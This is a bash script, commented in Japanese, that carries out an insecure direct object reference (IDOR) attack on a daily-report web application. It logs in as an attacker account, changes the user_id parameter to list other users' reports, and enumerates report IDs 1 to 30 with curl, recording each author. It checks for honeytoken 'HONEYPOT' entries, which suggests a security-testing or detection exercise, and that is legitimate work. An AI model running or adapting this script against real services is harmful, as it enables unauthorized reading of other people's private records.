#!/bin/bash
# IDOR: 他ユーザーの日報を不正閲覧
# user_id パラメータを操作して他ユーザーのデータにアクセス

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-user1@example.com:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)

log "=== IDOR: 他ユーザーの日報閲覧 ==="
log "ログイン: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# 自分の日報一覧を取得（正常ケース）
log "自分の日報一覧を確認..."
MY_REPORTS=$(get "/daily-reports")
MY_ID=$(echo "$MY_REPORTS" | grep -oP '/daily-reports/\K\d+' | head -1)
ok "自分の日報 ID (例): $MY_ID"
sleep_delay

# user_id パラメータを操作して他ユーザーの日報一覧を取得
log "他ユーザーの日報一覧を取得 (user_id=2,3,4,5)..."
for UID in 1 2 3 4 5; do
    RESP=$(get "/daily-reports?user_id=$UID")
    COUNT=$(echo "$RESP" | grep -oP '/daily-reports/\K\d+' | wc -l | xargs)
    if [ "$COUNT" -gt 0 ]; then
        ok "user_id=$UID の日報が $COUNT 件取得できた"

        # ハニートークン日報の検知
        if echo "$RESP" | grep -qi "HONEYPOT"; then
            warn "!!! ハニートークン日報に到達 (user_id=$UID) !!!"
        fi
    fi
    sleep 0.3
done
sleep_delay

# 日報 ID を連番で総当たり
log "日報 ID 連番スキャン (1-30)..."
FOUND=0
for ID in $(seq 1 30); do
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$BASE_URL/daily-reports/$ID")
    if [ "$STATUS" = "200" ]; then
        BODY=$(get "/daily-reports/$ID")
        AUTHOR=$(echo "$BODY" | grep -oP '投稿者[：:]\s*\K[^\s<]+' | head -1)
        HONEYPOT=$(echo "$BODY" | grep -c "HONEYPOT")
        if [ "$HONEYPOT" -gt 0 ]; then
            warn "!!! ハニートークン日報発見: ID=$ID !!!"
        else
            ok "他ユーザーの日報: ID=$ID (作成者: $AUTHOR)"
        fi
        FOUND=$((FOUND + 1))
    fi
    sleep 0.2
done

ok "IDORスキャン完了: $FOUND 件の日報を閲覧"
log "IDOR 攻撃完了"
